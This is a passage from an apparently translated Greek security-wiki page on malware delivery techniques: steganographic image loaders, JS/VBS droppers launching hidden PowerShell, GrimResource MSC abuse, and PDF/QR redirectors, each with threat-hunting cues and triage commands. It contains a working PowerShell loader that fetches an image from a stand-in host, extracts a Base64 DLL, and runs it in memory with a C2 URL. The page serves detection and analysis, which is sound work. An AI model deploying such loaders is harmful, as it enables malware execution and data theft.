- Στάδιο 1: Αρχειοθετημένο dropper JS/VBS → αποκωδικοποιεί το ενσωματωμένο Base64 → εκκινεί PowerShell stager με -nop -w hidden -ep bypass.
- Στάδιο 2: PowerShell stager → κατεβάζει εικόνα, απομονώνει Base64 οριοθετημένο από δείκτες, φορτώνει το DLL .NET στη μνήμη και καλεί τη μέθοδό του (π.χ. VAI), περνώντας τη διεύθυνση URL του C2 και τις επιλογές.
- Στάδιο 3: Ο loader ανακτά το τελικό payload και συνήθως το εισάγει μέσω process hollowing σε ένα έμπιστο εκτελέσιμο (συνήθως το MSBuild.exe).<sup>[[7]](#references)[[8]](#references)</sup> Δείτε περισσότερα για το process hollowing και την εκτέλεση μέσω έμπιστων βοηθητικών προγραμμάτων εδώ:

{{#ref}}
../../reversing/common-api-used-in-malware.md
{{#endref}}

Παράδειγμα PowerShell για εξαγωγή ενός DLL από εικόνα και κλήση μιας μεθόδου .NET στη μνήμη:

<details>
<summary>Εξαγωγέας και loader payload stego σε PowerShell</summary>

```powershell
# Download the carrier image and extract a Base64 DLL between custom markers, then load and invoke it in-memory
param(
  [string]$Url    = 'https://example.com/payload.gif',
  [string]$StartM = '<<sudo_png>>',
  [string]$EndM   = '<<sudo_odt>>',
  [string]$EntryType = 'Loader',
  [string]$EntryMeth = 'VAI',
  [string]$C2    = 'https://c2.example/payload'
)
$img = (New-Object Net.WebClient).DownloadString($Url)
$start = $img.IndexOf($StartM)
$end   = $img.IndexOf($EndM)
if($start -lt 0 -or $end -lt 0 -or $end -le $start){ throw 'markers not found' }
$b64 = $img.Substring($start + $StartM.Length, $end - ($start + $StartM.Length))
$bytes = [Convert]::FromBase64String($b64)
$asm = [Reflection.Assembly]::Load($bytes)
$type = $asm.GetType($EntryType)
$method = $type.GetMethod($EntryMeth, [Reflection.BindingFlags] 'Public,Static,NonPublic')
$null = $method.Invoke($null, @($C2, $env:PROCESSOR_ARCHITECTURE))
```

</details>

Σημειώσεις
- Πρόκειται για το ATT&CK T1027.003 (στεγανογραφία/απόκρυψη με δείκτες).<sup>[[6]](#references)</sup> Οι δείκτες διαφέρουν ανά εκστρατεία.
- Η παράκαμψη AMSI/ETW και η αποκωδικοποίηση συμβολοσειρών χρησιμοποιούνται συχνά πριν από τη φόρτωση της συναρμολόγησης.
- Αναζήτηση απειλών: σαρώστε τις ληφθείσες εικόνες για γνωστούς οριοθέτες· εντοπίστε το PowerShell που αποκτά πρόσβαση σε εικόνες και αποκωδικοποιεί αμέσως blobs Base64.

Δείτε επίσης εργαλεία stego και τεχνικές απομόνωσης:

{{#ref}}
../../stego/workflow/README.md#quick-triage-checklist
{{#endref}}

## <span class="translation-source-anchor" id="jsvbs-droppers--base64-powershell-staging"></span>Droppers JS/VBS → προετοιμασία PowerShell μέσω Base64

Ένα επαναλαμβανόμενο αρχικό στάδιο είναι ένα μικρό, έντονα συσκοτισμένο `.js` ή `.vbs` που παραδίδεται μέσα σε ένα αρχείο αρχειοθήκης. Ο μοναδικός του σκοπός είναι να αποκωδικοποιήσει μια ενσωματωμένη συμβολοσειρά Base64 και να εκκινήσει το PowerShell με `-nop -w hidden -ep bypass`, ώστε να ξεκινήσει το επόμενο στάδιο μέσω HTTPS.<sup>[[5]](#references)</sup>

Σκελετός λογικής (αφηρημένα):
- Ανάγνωση των περιεχομένων του ίδιου του αρχείου
- Εντοπισμός ενός blob Base64 ανάμεσα σε άχρηστες συμβολοσειρές
- Αποκωδικοποίηση σε PowerShell ASCII
- Εκτέλεση με `wscript.exe`/`cscript.exe` που καλεί το `powershell.exe`

Ενδείξεις για αναζήτηση απειλών
- Συνημμένα JS/VBS σε αρχεία αρχειοθήκης που εκκινούν το `powershell.exe` με `-enc`/`FromBase64String` στη γραμμή εντολών.
- Το `wscript.exe` εκκινεί το `powershell.exe -nop -w hidden` από προσωρινές διαδρομές χρήστη.

## <span class="translation-source-anchor" id="msc-documents-as-execution-containers-grimresource"></span>Έγγραφα MSC ως φορείς εκτέλεσης (GrimResource)

Τα αρχεία Microsoft Management Console (`.msc`) είναι ορισμοί κονσόλας XML που ανοίγονται συνήθως από το `mmc.exe`. Το **GrimResource** εκμεταλλεύεται μια αναφορά `StringTable` σε έναν πόρο `apds.dll` που περιέχει ένα παλιό πρωτόγονο XSS, με αποτέλεσμα, όταν ένας χρήστης ανοίγει την τροποποιημένη κονσόλα, να εκτελείται JavaScript μέσα στο `mmc.exe`. Τα δείγματα που παρατηρήθηκαν συνδύαζαν συσκότιση βασισμένη στο `transformNode` με το **DotNetToJScript** για την εκκίνηση ενός φορτίου .NET χωρίς τη συνήθη διαδρομή μέσω μακροεντολών του Office.<sup>[[9]](#references)</sup>

Για στατική διαλογή, αντιμετωπίστε ένα μη έμπιστο MSC ως κείμενο και **μην** κάνετε διπλό κλικ σε αυτό:<sup>[[9]](#references)</sup>

```bash
file lure.msc
xmllint --format lure.msc > lure.formatted.xml
grep -Eina 'apds\.dll|res://|StringTable|transformNode|ActiveXObject|FromBase64String' lure.formatted.xml
strings -el lure.msc | grep -Ei 'powershell|cmd\.exe|http|base64'
```

Ενδείξεις υψηλής αξίας κατά τον εντοπισμό κατά τον χρόνο εκτέλεσης είναι το `mmc.exe` να φορτώνει το CLR ή στοιχεία σεναρίων, να δημιουργεί συνδέσεις δικτύου ή να εκκινεί τα `powershell.exe`, `cmd.exe`, `wscript.exe`, `cscript.exe`, `mshta.exe`, `rundll32.exe` ή κάποιο μη αναμενόμενο εκτελέσιμο αρχείο. Η μορφή είναι νόμιμη, επομένως οι ανιχνεύσεις θα πρέπει να συσχετίζουν **την προέλευση + ύποπτο περιεχόμενο XML/σεναρίων + τη συμπεριφορά του `mmc.exe`** , αντί να αποκλείουν κάθε MSC.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="pdfqr-redirectors-and-payload-gating"></span>Ανακατευθυντές PDF/QR και επιλεκτική παράδοση φορτίου

Ένα PDF δεν χρειάζεται εκμετάλλευση ευπάθειας για να αποδειχθεί χρήσιμο. Πρόσφατες εκστρατείες τοποθετούν έναν **κωδικό QR ή έναν συνηθισμένο σύνδεσμο** σε ένα έγγραφο που φαίνεται αβλαβές, μεταφέρουν την περιήγηση εκτός των ελέγχων του ηλεκτρονικού ταχυδρομείου και εξατομικεύουν τον προορισμό με τη διεύθυνση του παραλήπτη. Η Microsoft κατέγραψε PDF του 2025, των οποίων οι διευθύνσεις URL QR ήταν μοναδικές για κάθε παραλήπτη και οδηγούσαν σε υποδομή υποκλοπής διαπιστευτηρίων RaccoonO365· μια παράλληλη αλυσίδα χρησιμοποιούσε περιορισμούς βάσει IP/περιβάλλοντος, ώστε να επιστρέφει διαδρομή JavaScript/MSI σε επιλεγμένους επισκέπτες, αλλά ένα αβλαβές PDF σε σαρωτές ή μη επιτρεπόμενους πελάτες.<sup>[[10]](#references)</sup>

Εξετάστε τόσο τις ενέργειες του PDF όσο και τους κωδικούς QR που αποδίδονται. Ένας κωδικός QR μπορεί να είναι σχεδιασμένος ως διανυσματικό γραφικό αντί να είναι αποθηκευμένος ως εξαγώγιμη εικόνα, γι’ αυτό μετατρέψτε κάθε σελίδα σε εικόνα, εκτός από την εξαγωγή των ενσωματωμένων εικόνων:

```bash
pdfid.py lure.pdf
pdfdetach -list lure.pdf
qpdf --qdf --object-streams=disable lure.pdf expanded.pdf
grep -aE '/(URI|OpenAction|AA|Launch|EmbeddedFile)|https?://' expanded.pdf
pdfimages -png lure.pdf image
pdftoppm -png -r 300 lure.pdf page
zbarimg --quiet image-*.png page-*.png
```

Εξετάστε τους αποκωδικοποιημένους προορισμούς και τις ανακατευθύνσεις από ένα απομονωμένο σύστημα ανάλυσης, χωρίς να συνδεθείτε. Χρήσιμα χαρακτηριστικά για τον εντοπισμό περιλαμβάνουν PDF που περιέχουν μόνο QR με σχεδόν κενά σώματα μηνυμάτων ηλεκτρονικού ταχυδρομείου, τη διεύθυνση ηλεκτρονικού ταχυδρομείου του παραλήπτη ενσωματωμένη σε παράμετρο ερωτήματος, πολλαπλές ανακατευθύνσεις μέσω αξιόπιστων υπηρεσιών φιλοξενίας και διαφορετικό περιεχόμενο ανάλογα με την IP, τη γεωγραφική θέση, τα cookie, τον παραπέμποντα ή τον παράγοντα χρήστη. Συγκρίνετε τα αιτήματα με ελεγχόμενα προφίλ, καθώς μια μεμονωμένη λήψη σε sandbox μπορεί να λάβει μόνο το δόλωμα.<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="windows-files-to-steal-ntlm-hashes"></span>Αρχεία Windows για υποκλοπή κατακερματισμών NTLM

Δείτε τη σελίδα σχετικά με τα **σημεία όπου γίνεται υποκλοπή διαπιστευτηρίων NTLM**:

{{#ref}}
../../windows-hardening/ntlm/places-to-steal-ntlm-creds.md
{{#endref}}




## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [HTB Job – Μακροεντολή LibreOffice → webshell IIS → GodPotato](https://0xdf.gitlab.io/2026/01/26/htb-job.html)
- [2] [Check Point Research – Εκστρατεία ZipLine: Μια εξελιγμένη επίθεση ηλεκτρονικού ψαρέματος με στόχο εταιρείες των ΗΠΑ](https://research.checkpoint.com/2025/zipline-phishing-campaign/)
- [3] [Rapid7 – Malware à la Mode: Παρακολούθηση των τακτικών του Dropping Elephant μέσω μιας αλυσίδας φορτωτών με θέμα την Κίνα](https://www.rapid7.com/blog/post/tr-malware-tracking-dropping-elephant-tradecraft-china-themed-loader-chain)
- [4] [Υποκλοπή του TypeLib – Νέα τεχνική εμμονής COM (CICADA8)](https://cicada-8.medium.com/hijack-the-typelib-new-com-persistence-technique-32ae1d284661)
- [5] [Unit 42 – Ο φορτωτής PhantomVAI παραδίδει μια σειρά από προγράμματα υποκλοπής πληροφοριών](https://unit42.paloaltonetworks.com/phantomvai-loader-delivers-infostealers/)
- [6] [MITRE ATT&CK – Στεγανογραφία (T1027.003)](https://attack.mitre.org/techniques/T1027/003/)
- [7] [MITRE ATT&CK – Απόκρυψη διεργασίας (T1055.012)](https://attack.mitre.org/techniques/T1055/012/)
- [8] [MITRE ATT&CK – Εκτέλεση μέσω διαμεσολάβησης με αξιόπιστα βοηθητικά εργαλεία προγραμματιστών: MSBuild (T1127.001)](https://attack.mitre.org/techniques/T1127/001/)
- [9] [Elastic Security Labs – GrimResource: Κονσόλα διαχείρισης της Microsoft για αρχική πρόσβαση και αποφυγή εντοπισμού](https://www.elastic.co/security-labs/threat-command/grimresource)
- [10] [Ιστολόγιο ασφάλειας της Microsoft – Οι φορείς απειλών εκμεταλλεύονται τη φορολογική περίοδο για να εξαπολύσουν εκστρατείες ηλεκτρονικού ψαρέματος με φορολογικό θέμα](https://www.microsoft.com/en-us/security/blog/2025/04/03/threat-actors-leverage-tax-season-to-deploy-tax-themed-phishing-campaigns/)
- [11] [Cisco Talos – αλυσίδα παράδοσης UAT-11587 και κερκόπορτα Antino](https://blog.talosintelligence.com/china-nexus-uat-11587-targets-government-and-policy-organizations-across-asia-with-antino-backdoor/)
- [12] [FortiGuard Labs - Το BITTER διευρύνει το οπλοστάσιό του με το PapRAT](https://www.fortinet.com/blog/threat-research/bitter-expands-its-arsenal-with-paprat)
- [13] [Microsoft Learn - εντολή ftp](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/ftp)
- [14] [LOLBAS - Ftp.exe](https://lolbas-project.github.io/lolbas/Binaries/Ftp/)
- [15] [Microsoft Learn - Τύπος προσαρμοσμένης ενέργειας 2](https://learn.microsoft.com/en-us/windows/win32/msi/custom-action-type-2)
- [16] [Microsoft Learn - Επιλογές επεξεργασίας επιστροφής προσαρμοσμένης ενέργειας](https://learn.microsoft.com/en-us/windows/win32/msi/custom-action-return-processing-options)
- [17] [Virus Bulletin - Gorbag: Ορκ στα σύνορα (λευκή βίβλος)](https://virusbulletin.com/uploads/pdf/conference/vb2026/papers/Gorbag-Orcs-at-the-border.pdf)
- [18] [Έρευνα της ESET - Gorbag: Ορκ στα σύνορα συλλέγουν πληροφορίες από την Ουκρανία](https://welivesecurity.com/en/eset-research/gorbag-orcs-border-harvesting-intelligence-ukraine)

{{#include ../../banners/hacktricks-training.md}}
